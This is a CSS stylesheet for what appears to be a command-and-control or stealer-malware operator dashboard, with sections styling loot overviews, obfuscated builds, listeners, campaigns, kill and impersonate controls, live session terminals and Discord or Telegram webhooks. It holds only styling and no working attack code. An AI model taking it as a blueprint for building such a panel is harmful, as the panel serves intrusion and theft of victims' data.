  .map-empty { position: absolute; inset: 0; display: flex; align-items: center; justify-content: center; color: rgba(255,255,255,0.2); font-size: 13px; pointer-events: none; z-index: 1000; }
  :global(.lmap-tip) { background: rgba(13,17,23,0.95) !important; border: 1px solid rgba(255,255,255,0.15) !important; color: #ccc !important; font-family: monospace !important; font-size: 11px !important; line-height: 1.5 !important; padding: 6px 10px !important; border-radius: 4px !important; box-shadow: 0 2px 8px rgba(0,0,0,0.6) !important; white-space: nowrap !important; }
  :global(.lmap-tip strong) { color: #e2e8f0 !important; }
  :global(.lmap-tip::before) { display: none; }
  :global(.leaflet-control-attribution) { background: rgba(13,17,23,0.7) !important; color: rgba(255,255,255,0.3) !important; font-size: 9px !important; }
  :global(.leaflet-control-attribution a) { color: rgba(255,255,255,0.4) !important; }
  :global(.leaflet-control-zoom a) { background: #1a1a1a !important; color: #aaa !important; border-color: rgba(255,255,255,0.15) !important; }
  :global(.leaflet-control-zoom a:hover) { background: #252525 !important; color: #fff !important; }
  .map-count { color: rgba(255,255,255,0.3); font-size: 12px; }
  .map-legend { display: flex; align-items: center; gap: 8px; margin-top: 6px; font-size: 11px; color: rgba(255,255,255,0.4); }
  .legend-dot { display: inline-block; width: 8px; height: 8px; border-radius: 50%; margin-right: 2px; }
  .legend-desktop { background: rgba(52,211,153,0.9); }
  .legend-android { background: rgba(96,165,250,0.9); }
  .legend-login { background: rgba(251,191,36,0.9); }
  .map-summary { margin-left: auto; }
  .map-filters { display: flex; align-items: center; gap: 12px; margin-bottom: 6px; font-size: 11px; color: rgba(255,255,255,0.5); }
  .map-toggle { display: flex; align-items: center; gap: 4px; cursor: pointer; }
  .map-toggle input { width: 13px; height: 13px; accent-color: #4ade80; cursor: pointer; }
  .map-os-filter { background: #141414; border: 1px solid rgba(255,255,255,0.12); border-radius: 3px; color: #aaa; font-size: 11px; padding: 2px 6px; outline: none; cursor: pointer; margin-left: auto; }
  .sess-reassign-row td { padding: 6px 8px !important; background: rgba(255,255,255,0.02); }
  .sess-reassign-picker { display: flex; align-items: center; gap: 8px; }
  .sess-reassign-label { font-family: var(--mono); font-size: 0.65rem; font-weight: 700; letter-spacing: 0.08em; color: var(--text-3); white-space: nowrap; }
  .map-login-filters { display: flex; flex-wrap: wrap; gap: 6px; align-items: center; margin-top: 6px; padding: 6px 0; border-top: 1px solid rgba(255,255,255,0.06); }
  .map-filter-label { font-family: var(--mono); font-size: 0.6rem; font-weight: 700; letter-spacing: 0.1em; color: var(--text-3); white-space: nowrap; }
  .map-filter-sep { color: var(--text-3); font-size: 0.8rem; }
  .map-filter-active { font-family: var(--mono); font-size: 0.65rem; color: var(--accent); padding: 2px 6px; border: 1px solid rgba(74,222,128,0.4); border-radius: 3px; }

  /* Command History */
  .clickable-row { cursor: pointer; }
  .clickable-row:hover { background: rgba(255,255,255,0.04); }
  .row-active { background: rgba(255,255,255,0.06); }
  .cmd-toggle { color: rgba(255,255,255,0.2); font-size: 10px; text-align: center; width: 24px; }
  .cmd-history-row td { padding: 0 !important; }
  .cmd-history-list { max-height: 240px; overflow-y: auto; padding: 4px 8px; display: flex; flex-direction: column; gap: 2px; }
  .cmd-entry { display: flex; align-items: center; gap: 8px; padding: 3px 6px; font-size: 11px; border-radius: 2px; background: rgba(255,255,255,0.02); }
  .cmd-entry:hover { background: rgba(255,255,255,0.04); }
  .cmd-time { color: rgba(255,255,255,0.25); min-width: 120px; font-variant-numeric: tabular-nums; }
  .cmd-user { color: #8b9dc3; min-width: 60px; }
  .cmd-name { color: #fbbf24; font-weight: 600; font-family: monospace; }
  .cmd-args { color: rgba(255,255,255,0.35); font-family: monospace; overflow: hidden; text-overflow: ellipsis; white-space: nowrap; max-width: 200px; }
  .cmd-status { padding: 1px 5px; border-radius: 2px; font-size: 10px; font-weight: 600; text-transform: uppercase; }
  .cmd-sent { background: rgba(96,165,250,0.12); color: #60a5fa; }
  .cmd-ok { background: rgba(52,211,153,0.12); color: #34d399; }
  .cmd-err { background: rgba(239,68,68,0.12); color: #ef4444; }

  /* Builds Overview */
  .build-filters { display: flex; flex-wrap: wrap; gap: 6px; margin-bottom: 10px; align-items: center; }
  .build-filter-input { background: transparent; border: 1px solid var(--border); color: var(--text); font-family: var(--mono); font-size: 11px; padding: 4px 8px; min-width: 160px; flex: 1; }
  .build-filter-input::placeholder { color: rgba(255,255,255,0.25); }
  .build-filter-select { background: transparent; border: 1px solid var(--border); color: var(--text); font-family: var(--mono); font-size: 10px; padding: 4px 6px; }
  .build-filter-select option { background: #0a0e14; color: var(--text); }
  .obfusc-tags { font-size: 10px; color: #a78bfa; }
  .text-muted { color: rgba(255,255,255,0.2); }
  .builds-table td { font-size: 11px; }
  .build-name { color: #e2e8f0; font-weight: 500; max-width: 140px; overflow: hidden; text-overflow: ellipsis; white-space: nowrap; }
  .build-user { color: #8b9dc3; }
  .mod-count { padding: 1px 6px; border-radius: 3px; background: rgba(251,191,36,0.1); color: #fbbf24; font-size: 10px; font-weight: 600; cursor: default; }
  .session-count { font-variant-numeric: tabular-nums; }
  .token-cell { display: flex; align-items: center; gap: 6px; }
  .token-badge { padding: 1px 5px; border-radius: 2px; font-size: 10px; font-weight: 600; text-transform: uppercase; }
  .token-active { background: rgba(52,211,153,0.12); color: #34d399; }
  .token-revoked { background: rgba(239,68,68,0.12); color: #ef4444; }
  .status-badge { padding: 1px 6px; border-radius: 3px; font-size: 10px; font-weight: 700; text-transform: uppercase; letter-spacing: .04em; }
  .badge-ok { background: rgba(52,211,153,0.12); color: #34d399; }
  .badge-warn { background: rgba(251,191,36,0.12); color: #fbbf24; }
  .status-badge.suspended { background: rgba(239,68,68,0.12); color: #ef4444; }

  /* Listeners */
  .listener-grid { display: grid; grid-template-columns: repeat(auto-fill, minmax(160px, 1fr)); gap: 10px; }
  .listener-card { border: 1px solid var(--border); padding: 10px; display: flex; flex-direction: column; gap: 8px; }
  .listener-stopped { opacity: 0.5; }
  .listener-top { display: flex; justify-content: space-between; align-items: center; }
  .listener-name { font-family: var(--mono); font-size: 12px; font-weight: 700; color: var(--text); letter-spacing: 0.08em; }
  .listener-type { font-family: var(--mono); font-size: 9px; font-weight: 600; letter-spacing: 0.1em; color: var(--text-3); text-transform: uppercase; }
  .listener-port { font-family: var(--mono); font-size: 18px; font-weight: 700; color: var(--text); font-variant-numeric: tabular-nums; }
  .listener-bottom { display: flex; justify-content: space-between; align-items: center; }
  .listener-status { font-family: var(--mono); font-size: 9px; font-weight: 700; letter-spacing: 0.12em; padding: 2px 6px; }
  .ls-running { background: rgba(52,211,153,0.12); color: #34d399; }
  .ls-stopped { background: rgba(239,68,68,0.12); color: #ef4444; }

  /* Campaigns */
  .campaign-list { display: flex; flex-direction: column; gap: 8px; }
  .campaign-card { border: 1px solid var(--border); }
  .campaign-archived { opacity: 0.6; }
  .campaign-header { display: flex; justify-content: space-between; align-items: center; padding: 10px 12px; cursor: pointer; }
  .campaign-header:hover { background: rgba(255,255,255,0.03); }
  .campaign-info { display: flex; align-items: center; gap: 8px; }
  .campaign-name { font-family: var(--mono); font-size: 12px; font-weight: 700; color: var(--text); letter-spacing: 0.05em; }
  .campaign-status-badge { font-family: var(--mono); font-size: 9px; font-weight: 700; letter-spacing: 0.12em; padding: 2px 6px; }
  .cs-active { background: rgba(52,211,153,0.12); color: #34d399; }
  .cs-archived { background: rgba(251,191,36,0.12); color: #fbbf24; }
  .cs-closed { background: rgba(239,68,68,0.12); color: #ef4444; }
  .campaign-meta { display: flex; gap: 12px; font-family: var(--mono); font-size: 10px; color: var(--text-3); }
  .campaign-detail { padding: 0 12px 12px; border-top: 1px solid var(--border); display: flex; flex-direction: column; gap: 8px; padding-top: 10px; }
  .campaign-desc { font-size: 11px; color: var(--text-2); margin: 0; }
  .campaign-actions-row { display: flex; gap: 6px; }
  .campaign-sub { font-family: var(--mono); font-size: 9px; font-weight: 700; letter-spacing: 0.12em; color: var(--text-3); margin: 6px 0 2px; }
  .campaign-members { display: flex; flex-direction: column; gap: 3px; }
  .cm-row { display: flex; align-items: center; gap: 8px; }
  .cm-user { font-family: var(--mono); font-size: 11px; color: #8b9dc3; min-width: 100px; }
  .cm-role { font-family: var(--mono); font-size: 9px; font-weight: 600; letter-spacing: 0.1em; color: var(--text-3); text-transform: uppercase; }
  .cm-add-row { display: flex; gap: 6px; align-items: center; margin-top: 4px; }

  /* Gate Control */
  .gate-actions { display: flex; gap: 4px; }
  .gate-btn { padding: 2px 6px; border-radius: 2px; font-size: 10px; font-weight: 600; font-family: inherit; cursor: pointer; border: 1px solid; text-transform: uppercase; background: none; transition: background 0.15s; }
  .gate-kill { color: #fbbf24; border-color: rgba(251,191,36,0.3); }
  .gate-kill:hover { background: rgba(251,191,36,0.12); }
  .gate-revoke { color: #ef4444; border-color: rgba(239,68,68,0.3); }
  .gate-revoke:hover { background: rgba(239,68,68,0.12); }
  .tbtn-impersonate { color: #fbbf24; border-color: rgba(251,191,36,0.3); }
  .tbtn-impersonate:hover { background: rgba(251,191,36,0.1); border-color: rgba(251,191,36,0.5); }

  /* Loot Overview */
  .loot-type-select { background: rgba(255,255,255,0.04); border: 1px solid rgba(255,255,255,0.1); color: #ccc; padding: 4px 8px; border-radius: 3px; font-size: 12px; font-family: inherit; }
  .loot-summary { display: flex; gap: 10px; flex-wrap: wrap; align-items: center; margin-bottom: 10px; padding: 8px; border-radius: 4px; background: rgba(255,255,255,0.02); }
  .loot-stat { display: flex; flex-direction: column; align-items: center; min-width: 60px; }
  .loot-stat-val { font-size: 18px; font-weight: 700; color: #e2e8f0; font-variant-numeric: tabular-nums; }
  .loot-stat-label { font-size: 10px; color: rgba(255,255,255,0.3); text-transform: uppercase; }
  .loot-tag-chip { display: flex; gap: 4px; align-items: center; padding: 3px 8px; border-radius: 3px; background: rgba(255,255,255,0.04); font-size: 11px; }
  .loot-tag-name { color: #fbbf24; font-weight: 600; text-transform: uppercase; }
  .loot-tag-count { color: rgba(255,255,255,0.5); }
  .loot-tag-size { color: rgba(255,255,255,0.3); }
  .loot-users { display: flex; gap: 8px; flex-wrap: wrap; margin-bottom: 8px; }
  .loot-user-row { display: flex; gap: 6px; align-items: center; padding: 3px 8px; border-radius: 3px; background: rgba(255,255,255,0.03); font-size: 11px; }
  .loot-user-name { color: #8b9dc3; font-weight: 500; }
  .loot-user-count { color: rgba(255,255,255,0.4); }
  .loot-user-size { color: rgba(255,255,255,0.3); font-variant-numeric: tabular-nums; }
  .loot-file-tag { padding: 1px 5px; border-radius: 2px; font-size: 10px; font-weight: 600; background: rgba(251,191,36,0.1); color: #fbbf24; text-transform: uppercase; }
  .bulk-row { display: flex; gap: 12px; flex-wrap: wrap; margin-bottom: 10px; }
  .bulk-field { display: flex; flex-direction: column; gap: 4px; }
  .bulk-field-grow { flex: 1; min-width: 150px; }
  .bulk-label { font-family: var(--mono); font-size: 9px; font-weight: 700; letter-spacing: 0.12em; color: var(--text-3); }
  .bulk-select, .bulk-input { background: transparent !important; border: 1px solid var(--border) !important; color: var(--text) !important; font-family: var(--mono) !important; font-size: 11px !important; padding: 4px 8px !important; }
  .bulk-select option { background: #0a0e14; color: var(--text); }
  .bulk-actions { display: flex; align-items: center; gap: 10px; margin-bottom: 8px; }
  .bulk-warn { font-family: var(--mono); font-size: 11px; color: #fbbf24; }
  .tbtn-danger { border-color: #ef4444; color: #ef4444; }
  .tbtn-danger:hover { background: rgba(239,68,68,0.1); }
  .bulk-result { font-family: var(--mono); font-size: 11px; padding: 6px 10px; border: 1px solid var(--border); color: #34d399; }
  .bulk-error { color: #ef4444; border-color: rgba(239,68,68,0.3); }
  .bulk-session-list { max-height: 200px; overflow-y: auto; border: 1px solid var(--border); border-radius: 4px; margin-bottom: 10px; padding: 4px 0; }
  .bulk-session-item { display: flex; align-items: center; gap: 8px; padding: 4px 10px; cursor: pointer; font-size: 11px; transition: background 0.1s; }
  .bulk-session-item:hover { background: rgba(255,255,255,0.03); }
  .bulk-session-selected { background: rgba(99,102,241,0.1); }
  .bulk-session-item input[type="checkbox"] { accent-color: var(--accent); }
  .bulk-sess-id { font-family: var(--mono); color: var(--text); }
  .bulk-sess-meta { color: var(--text-3); }
  .session-actions { display: flex; gap: 4px; }
  .tbtn-sm { font-size: 9px; padding: 2px 6px; }
  .tbtn-warn { border-color: #fbbf24; color: #fbbf24; }
  .tbtn-warn:hover { background: rgba(251,191,36,0.1); }
  .watch-overlay { position: fixed; inset: 0; background: rgba(0,0,0,0.7); display: flex; align-items: center; justify-content: center; z-index: 1000; }
  .watch-panel { width: min(900px, 90vw); height: min(600px, 80vh); background: #0a0e14; border: 1px solid var(--border); display: flex; flex-direction: column; }
  .watch-header { display: flex; align-items: center; gap: 10px; padding: 8px 12px; border-bottom: 1px solid var(--border); }
  .watch-title { font-family: var(--mono); font-size: 11px; font-weight: 700; letter-spacing: 0.1em; color: var(--text); flex: 1; }
  .watch-mode-badge { font-family: var(--mono); font-size: 9px; font-weight: 700; letter-spacing: 0.12em; padding: 2px 8px; background: rgba(52,211,153,0.12); color: #34d399; }
  .watch-shadow { background: rgba(251,191,36,0.12); color: #fbbf24; }
  .watch-term { flex: 1; overflow-y: auto; padding: 8px 12px; font-family: var(--mono); font-size: 12px; color: #c5c8c6; white-space: pre-wrap; word-break: break-all; line-height: 1.4; }
  .watch-input-row { display: flex; gap: 6px; padding: 6px 12px; border-top: 1px solid var(--border); }
  .watch-input { flex: 1 !important; background: transparent !important; border: 1px solid var(--border) !important; color: var(--text) !important; font-family: var(--mono) !important; font-size: 12px !important; padding: 4px 8px !important; }
  .watch-input::placeholder { color: rgba(255,255,255,0.25) !important; }
  .ann-create { margin-bottom: 12px; }
  .ann-textarea { width: 100%; background: transparent; border: 1px solid var(--border); color: var(--text); font-family: var(--mono); font-size: 12px; padding: 8px 10px; resize: vertical; min-height: 40px; }
  .ann-create-row { display: flex; gap: 8px; align-items: center; margin-top: 6px; }
  .ann-type-select { background: transparent; border: 1px solid var(--border); color: var(--text); font-family: var(--mono); font-size: 11px; padding: 4px 8px; }
  .ann-type-select option { background: #0a0e14; color: var(--text); }
  .ann-list { display: flex; flex-direction: column; gap: 4px; }
  .ann-item { display: flex; align-items: center; gap: 10px; padding: 6px 10px; border: 1px solid var(--border); font-family: var(--mono); font-size: 11px; }
  .ann-item-inactive { opacity: 0.4; }
  .ann-badge { font-size: 9px; font-weight: 700; letter-spacing: 0.1em; padding: 2px 6px; border-radius: 2px; flex-shrink: 0; }
  .ann-badge-info { background: rgba(59,130,246,0.15); color: #60a5fa; }
  .ann-badge-warning { background: rgba(251,191,36,0.15); color: #fbbf24; }
  .ann-badge-critical { background: rgba(239,68,68,0.15); color: #ef4444; }
  .ann-item-msg { flex: 1; color: var(--text); }
  .ann-item-time { color: var(--text-3); font-size: 10px; flex-shrink: 0; }
  .ann-item-dismissed { font-size: 9px; font-weight: 700; letter-spacing: 0.1em; color: var(--text-3); flex-shrink: 0; }
  .inv-create { margin-bottom: 12px; }
  .inv-create-row { display: flex; flex-wrap: wrap; gap: 8px; align-items: flex-end; }
  .ak-create { margin-bottom: 12px; }
  .ak-create-row { display: flex; flex-wrap: wrap; gap: 8px; align-items: flex-end; margin-bottom: 6px; }
  .ak-scopes-row { display: flex; flex-wrap: wrap; gap: 10px; align-items: center; padding: 6px 0; font-size: 11px; }
  .ak-scope-cb { display: flex; align-items: center; gap: 4px; cursor: pointer; font-family: var(--mono); font-size: 11px; color: var(--text-2); }
  .ak-reveal { margin: 10px 0; padding: 12px 14px; background: rgba(34,197,94,0.08); border: 1px solid rgba(34,197,94,0.3); border-radius: 4px; }
  .ak-reveal-label { display: block; font-size: 11px; color: #22c55e; margin-bottom: 8px; font-weight: 600; }
  .ak-reveal-box { display: flex; align-items: center; gap: 8px; flex-wrap: wrap; }
  .ak-reveal-key { font-family: var(--mono); font-size: 12px; color: var(--text-1); background: rgba(0,0,0,0.3); padding: 4px 8px; border-radius: 3px; word-break: break-all; flex: 1; }
  .ak-stale { color: #f59e0b; }
  .ak-calls { text-align: right; padding-right: 12px; color: var(--text-2); }
  .inv-field { display: flex; flex-direction: column; gap: 3px; }
  .inv-list { display: flex; flex-direction: column; gap: 4px; }
  .inv-item { display: flex; align-items: center; gap: 10px; padding: 6px 10px; border: 1px solid var(--border); font-family: var(--mono); font-size: 11px; }
  .inv-item-inactive { opacity: 0.4; }
  .inv-code { font-weight: 700; color: var(--text); min-width: 120px; overflow: hidden; text-overflow: ellipsis; white-space: nowrap; max-width: 200px; }
  .inv-tier { font-size: 9px; font-weight: 700; letter-spacing: 0.1em; padding: 2px 6px; border-radius: 2px; background: rgba(74,222,128,0.12); color: #4ade80; }
  .inv-tpl-badge { background: rgba(59,130,246,0.12) !important; color: #3b82f6 !important; text-transform: capitalize; }
  .tier-change-row { display: flex; align-items: center; gap: 8px; margin-top: 10px; flex-wrap: wrap; }
  .tier-change-row select { font-size: 0.72rem; padding: 3px 6px; background: var(--surface-2); border: 1px solid var(--border); border-radius: 4px; color: var(--text-1); }
  .inv-role-badge { font-size: 9px; font-weight: 700; letter-spacing: 0.1em; padding: 2px 6px; border-radius: 2px; background: rgba(251,191,36,0.12); color: #fbbf24; }
  .inv-uses { color: var(--text-2); }
  .inv-date { color: var(--text-3); font-size: 10px; }
  .inv-expires { color: var(--text-3); font-size: 10px; }
  .inv-expired { color: #ef4444; }
  .inv-revoked { font-size: 9px; font-weight: 700; letter-spacing: 0.1em; color: var(--text-3); }

  /* Webhooks */
  .wh-create { margin-bottom: 12px; }
  .wh-create-row { display: flex; flex-wrap: wrap; gap: 8px; align-items: flex-end; margin-bottom: 6px; }
  .wh-events-row { display: flex; align-items: center; gap: 8px; margin-top: 4px; }
  .wh-event-checks { display: flex; flex-wrap: wrap; gap: 8px; }
  .wh-event-label { display: flex; align-items: center; gap: 3px; font-size: 11px; color: var(--text-2); cursor: pointer; }
  .wh-event-label input { width: 13px; height: 13px; accent-color: #5865f2; cursor: pointer; }
  .wh-list { display: flex; flex-direction: column; gap: 4px; }
  .wh-item { display: flex; align-items: center; gap: 8px; padding: 6px 8px; border: 1px solid var(--border); border-radius: 4px; font-size: 11px; font-family: var(--mono); }
  .wh-disabled { opacity: 0.4; }
  .wh-type-badge { font-size: 9px; font-weight: 700; letter-spacing: 0.1em; padding: 2px 8px; border-radius: 3px; }
  .wh-discord { border: 1px solid rgba(88,101,242,0.3); color: #5865f2; }
  .wh-telegram { border: 1px solid rgba(38,166,230,0.3); color: #26a6e6; }
  .wh-http { border: 1px solid rgba(34,197,94,0.3); color: #22c55e; }
  .wh-signed-badge { font-family: var(--mono); font-size: 8px; font-weight: 700; padding: 1px 4px; border-radius: 2px; letter-spacing: 0.08em; background: rgba(251,191,36,0.12); color: #fbbf24; border: 1px solid rgba(251,191,36,0.25); margin-left: 4px; }
  .wh-target { color: var(--text-2); flex: 1; overflow: hidden; text-overflow: ellipsis; white-space: nowrap; }
  .wh-events-list { color: var(--text-3); font-size: 10px; max-width: 200px; overflow: hidden; text-overflow: ellipsis; white-space: nowrap; }
  .wh-log-panel { margin: 0 0 6px; border: 1px solid var(--border); border-top: none; border-radius: 0 0 5px 5px; background: var(--bg-2); padding: 10px 12px; }
  .wh-log-header { display: flex; align-items: center; gap: 10px; margin-bottom: 8px; }
  .wh-log-title { font-family: var(--mono); font-size: 0.62rem; letter-spacing: 0.09em; color: var(--text-3); }
  .wh-log-table { width: 100%; border-collapse: collapse; font-size: 0.7rem; }
  .wh-log-table th { text-align: left; padding: 3px 8px; color: var(--text-3); font-size: 0.6rem; letter-spacing: 0.07em; border-bottom: 1px solid var(--border); }
  .wh-log-table td { padding: 4px 8px; border-bottom: 1px solid var(--border-faint, #1e1e1e); }
  .wh-log-ts { color: var(--text-3); white-space: nowrap; }
  .wh-log-event { font-family: var(--mono); font-size: 0.65rem; }
  .wh-log-status { font-family: var(--mono); font-weight: 600; }
  .wh-log-ms { color: var(--text-3); font-variant-numeric: tabular-nums; }
  .wh-log-err { color: var(--red, #ef4444); font-size: 0.65rem; max-width: 240px; overflow: hidden; text-overflow: ellipsis; white-space: nowrap; }

  /* IP Rules */
  .ipr-create { margin-bottom: 12px; }
  .ipr-create-row { display: flex; flex-wrap: wrap; gap: 8px; align-items: flex-end; }
  .ipr-list { display: flex; flex-direction: column; gap: 4px; }
  .ipr-item { display: flex; align-items: center; gap: 8px; padding: 6px 8px; border: 1px solid var(--border); border-radius: 4px; font-size: 11px; font-family: var(--mono); }
  .ipr-type { font-size: 9px; font-weight: 700; letter-spacing: 0.1em; padding: 2px 8px; border-radius: 3px; }
  .ipr-block { border: 1px solid rgba(239,68,68,0.3); color: #ef4444; }
  .ipr-allow { border: 1px solid rgba(74,222,128,0.3); color: #4ade80; }
  .ipr-scope { color: var(--text-3); font-size: 10px; }
  .ipr-pattern { color: #e2e8f0; font-size: 12px; }
  .ipr-user { color: #fbbf24; font-size: 10px; }
  .ipr-note { color: var(--text-3); font-size: 10px; flex: 1; overflow: hidden; text-overflow: ellipsis; white-space: nowrap; }
  .ipr-date { color: var(--text-3); font-size: 10px; }

  /* Groups */
  .grp-create { margin-bottom: 12px; }
  .grp-list { display: flex; flex-direction: column; gap: 4px; }
  .grp-item { border: 1px solid var(--border); border-radius: 4px; font-family: var(--mono); font-size: 11px; }
  .grp-header { display: flex; align-items: center; gap: 8px; padding: 6px 8px; cursor: pointer; }
  .grp-header:hover { background: rgba(255,255,255,0.02); }
  .grp-name { font-weight: 700; color: #e2e8f0; }
  .grp-desc { color: var(--text-3); flex: 1; overflow: hidden; text-overflow: ellipsis; white-space: nowrap; }
  .grp-member-count { color: var(--text-2); font-size: 10px; }
  .grp-has-perms { font-size: 9px; font-weight: 700; letter-spacing: 0.1em; padding: 2px 6px; border-radius: 3px; border: 1px solid rgba(96,165,250,0.3); color: #60a5fa; }
  .grp-detail { padding: 8px 8px 10px; border-top: 1px solid var(--border); }
  .grp-member-list { display: flex; flex-wrap: wrap; gap: 4px; margin: 4px 0 6px; }
  .grp-member-chip { display: inline-flex; align-items: center; gap: 3px; padding: 2px 8px; border-radius: 3px; background: rgba(255,255,255,0.05); color: var(--text-2); font-size: 11px; }
  .grp-member-rm { background: none; border: none; color: var(--text-3); cursor: pointer; font-size: 11px; padding: 0 2px; }
  .grp-member-rm:hover { color: #ef4444; }
  .grp-add-member { display: flex; gap: 4px; align-items: center; }
  .grp-perm-toggle { margin-top: 10px; padding-top: 8px; border-top: 1px solid var(--border); }
  .detail-groups { display: flex; gap: 4px; flex-wrap: wrap; margin-bottom: 8px; }
  .grp-badge { font-family: var(--mono); font-size: 10px; font-weight: 700; letter-spacing: 0.05em; padding: 2px 8px; border-radius: 3px; border: 1px solid rgba(96,165,250,0.3); color: #60a5fa; }

  /* User tags */
  .tag-chips { display: flex; flex-wrap: wrap; gap: 4px; margin-bottom: 6px; min-height: 22px; }
  .tag-chip { display: inline-flex; align-items: center; gap: 3px; font-family: var(--mono); font-size: 0.65rem; font-weight: 600; padding: 2px 6px; border-radius: 3px; background: rgba(168,85,247,0.12); color: #c084fc; border: 1px solid rgba(168,85,247,0.25); }
  .tag-chip-sm { font-size: 0.58rem; padding: 1px 4px; max-width: 80px; overflow: hidden; text-overflow: ellipsis; white-space: nowrap; }
  .tag-rm { background: none; border: none; color: #c084fc; cursor: pointer; font-size: 0.8rem; line-height: 1; padding: 0; opacity: 0.6; }
  .tag-rm:hover { opacity: 1; }
  .tag-add-row { display: flex; gap: 6px; align-items: center; margin-top: 4px; }
  .tag-add-input { flex: 1 !important; max-width: 200px !important; }
  .tags-cell { max-width: 120px; }
  .ds-sub { font-size: 0.62rem; color: var(--text-3); font-weight: 400; }

  /* Audit preset chips */
  /* Alert rules */
  .ar-create { margin-bottom: 12px; }
  .ar-create-row { display: flex; flex-wrap: wrap; gap: 8px; align-items: flex-end; margin-bottom: 6px; }
  .ar-cond-toggle { display: flex; align-items: center; gap: 5px; cursor: pointer; }
  .ar-table-wrap { overflow-x: auto; }
  .ar-name { font-family: var(--mono); font-size: 0.78rem; }
  .ar-event-chip { font-family: var(--mono); font-size: 0.6rem; font-weight: 700; background: rgba(99,102,241,0.12); color: #818cf8; padding: 1px 5px; border-radius: 3px; }
  .ar-cond { font-family: var(--mono); font-size: 0.68rem; color: var(--text-2); }
  .ar-cond em { color: #f0a000; font-style: normal; }
  .ar-cond-any { color: var(--text-3); font-size: 0.65rem; }
  .ar-wh { font-size: 0.7rem; color: var(--text-2); }
  .ar-wh-cell, .ar-cond-cell { max-width: 160px; }
  .ar-actions { display: flex; gap: 4px; white-space: nowrap; }
  .ar-disabled td { opacity: 0.45; }
  .ar-disabled .tbtn { opacity: 1; }
  .ar-test-row td { padding: 2px 8px 6px; }
  .ar-test-result { font-family: var(--mono); font-size: 0.7rem; color: var(--text-2); }
  .audit-presets-row { display: flex; flex-wrap: wrap; align-items: center; gap: 5px; margin-bottom: 8px; }
  .audit-presets-label { font-size: 0.65rem; color: var(--text-3); font-family: var(--mono); letter-spacing: 0.05em; }
  .audit-preset-chip { display: inline-flex; align-items: center; background: rgba(99,102,241,0.1); border: 1px solid rgba(99,102,241,0.25); border-radius: 3px; overflow: hidden; }
  .audit-preset-btn { background: none; border: none; color: #818cf8; cursor: pointer; font-family: var(--mono); font-size: 0.65rem; padding: 2px 6px; }
  .audit-preset-btn:hover { background: rgba(99,102,241,0.15); }
  .audit-preset-rm { background: none; border: none; border-left: 1px solid rgba(99,102,241,0.2); color: #818cf8; cursor: pointer; font-size: 0.8rem; padding: 1px 5px; opacity: 0.6; }
  .audit-preset-rm:hover { opacity: 1; }
  .audit-save-wrap { display: flex; align-items: center; gap: 4px; margin-left: auto; }
  .audit-preset-input { width: 150px; }
  .audit-filters { margin-bottom: 12px; }
  .audit-filter-row { display: flex; flex-wrap: wrap; gap: 8px; align-items: flex-end; margin-bottom: 6px; }
  .audit-field { display: flex; flex-direction: column; gap: 3px; }
  .audit-field-grow { flex: 1; min-width: 150px; }
  .audit-count { font-family: var(--mono); font-size: 10px; color: var(--text-3); margin-bottom: 6px; }
  .audit-table-wrap { overflow-x: auto; max-height: 400px; overflow-y: auto; }
  .mono-cell { font-family: var(--mono); font-size: 10px; color: var(--text-2); }
  .detail-cell { font-family: var(--mono); font-size: 10px; color: var(--text-3); max-width: 300px; overflow: hidden; text-overflow: ellipsis; white-space: nowrap; }
  .row-revoked { opacity: 0.4; }
  .heatmap-wrap { overflow-x: auto; padding: 8px 0; }
  .mon-stat-row { display: flex; flex-wrap: wrap; gap: 10px; margin-bottom: 20px; }
  .mon-stat-card { display: flex; flex-direction: column; gap: 4px; background: rgba(255,255,255,0.03); border: 1px solid rgba(255,255,255,0.08); border-radius: 4px; padding: 10px 18px; min-width: 100px; }
  .mon-stat-label { font-family: var(--mono); font-size: 9px; letter-spacing: 1px; color: var(--text-3); text-transform: uppercase; }
  .mon-stat-val { font-family: var(--mono); font-size: 18px; font-weight: 700; color: var(--text-1); }
  .mon-stat-sub { font-size: 10px; font-weight: 400; color: var(--text-3); margin-left: 4px; }
  .mon-charts { display: flex; flex-direction: column; gap: 16px; }
  .mon-chart-panel { background: rgba(255,255,255,0.02); border: 1px solid rgba(255,255,255,0.07); border-radius: 4px; padding: 12px 14px; }
  .mon-chart-title { font-family: var(--mono); font-size: 9px; letter-spacing: 1px; color: var(--text-3); margin-bottom: 8px; }
  .mon-chart-panel canvas { display: block; width: 100%; height: 190px; min-height: 190px; max-height: 190px; }

  /* Server error log */
  .slog-list { display: flex; flex-direction: column; gap: 4px; max-height: 480px; overflow-y: auto; }
  .slog-entry { padding: 8px 10px; border-radius: 4px; border-left: 3px solid transparent; font-size: 0.78rem; background: rgba(255,255,255,0.03); transition: opacity 0.2s; }
  .slog-entry.slog-viewed { opacity: 0.45; }
  .slog-entry.slog-err { border-left-color: var(--red, #ef4444); }
  .slog-entry.slog-warn { border-left-color: #f59e0b; }
  .slog-meta { display: flex; align-items: center; gap: 8px; margin-bottom: 3px; flex-wrap: wrap; }
  .slog-level { font-family: var(--mono); font-size: 0.65rem; font-weight: 700; letter-spacing: 0.08em; padding: 1px 5px; border-radius: 3px; }
  .slog-level-err { background: rgba(239,68,68,0.15); color: #fca5a5; }
  .slog-level-warn { background: rgba(245,158,11,0.15); color: #fcd34d; }
  .slog-name { font-family: var(--mono); font-size: 0.65rem; color: var(--text-3); }
  .slog-ts { font-size: 0.65rem; color: var(--text-3); margin-left: auto; }
  .slog-new-badge { font-size: 0.6rem; font-family: var(--mono); letter-spacing: 0.1em; background: rgba(99,102,241,0.2); color: #a5b4fc; padding: 1px 5px; border-radius: 3px; }
  .slog-msg { color: var(--text-1); line-height: 1.4; word-break: break-word; }
  .slog-tb-wrap { margin-top: 5px; }
  .slog-tb-toggle { font-family: var(--mono); font-size: 0.65rem; color: var(--text-3); cursor: pointer; user-select: none; }
  .slog-tb-toggle:hover { color: var(--text-2); }
  .slog-tb { margin: 6px 0 0; padding: 8px; background: rgba(0,0,0,0.3); border-radius: 3px; font-size: 0.68rem; line-height: 1.5; overflow-x: auto; white-space: pre; color: #fca5a5; }
  .role-matrix-desc { font-size: 0.8rem; color: var(--text-3); margin: 0 0 0.75rem; }
  .role-matrix-wrap { overflow-x: auto; }
  .role-matrix { width: 100%; border-collapse: collapse; font-size: 0.75rem; }
  .role-matrix thead th { font-family: var(--mono); font-size: 0.6rem; letter-spacing: 0.1em; color: var(--text-3); padding: 6px 10px; border-bottom: 1px solid var(--border); text-align: center; }
  .role-matrix thead th.rm-cap { text-align: left; }
  .role-matrix tbody tr:nth-child(even) { background: rgba(255,255,255,0.02); }
  .role-matrix tbody td { padding: 5px 10px; border-bottom: 1px solid rgba(255,255,255,0.04); }
